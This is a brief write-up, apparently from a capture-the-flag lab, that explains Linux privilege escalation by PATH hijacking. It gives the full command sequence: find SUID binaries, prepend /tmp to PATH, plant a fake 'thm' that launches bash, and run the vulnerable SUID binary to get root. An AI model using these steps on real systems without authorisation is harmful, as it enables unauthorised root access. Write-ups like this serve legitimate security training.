***(Privilege Escalation with PATH)***


Personally, escalation trough ***PATH Hijacking*** is one of my favs. It let's you exploit a unusual binary with SUID on.

We see the binaries on our system typing the following cmd; 

-> `find / -perm -u=s -type f 2>/dev/null`

A common response would be the usual libraries of linux for example, but we can notice that the last line is a little strange, the path looks like -> `/home/murdoch/test`


When we change our location to the directory `/home/murdoch` and we `ls` there, we have to be aware of the existence of a script written in python named `thm.py`

If we type `nano thm.py` to see the content of the script more clearly, we find out the next lines:

`/usr/bin/python3`

`import os`
`import sys`

`try:` 
        `os.system("thm")`
`except:`
        `sys.exit()`


This means that inside this binary we got code that technically imports the operating system, and for our benefit it's run by root. This is exploitable due to the issue in '`os.system ("thm")`' its calling `thm` and it doesn't have and absolute path.


Knowing it, we are able to spoof this script for one created by us. How we can exploit this vuln?

Well, first of all I recommend you guys to export one writable directory to the main PATH, one as
`/tmp` for example. Let's do it with the following cmd:

-> `export PATH=/tmp:$PATH`

Then go to that directory and type the respective line to get the bash:

-> `cd /tmp` and then 
`echo /bin/bash > thm`

Don't forget to give the file all the permissions with `chmod 777 thm`

Last step is running the binary `/home/murdoch/test` and enjoying your root!
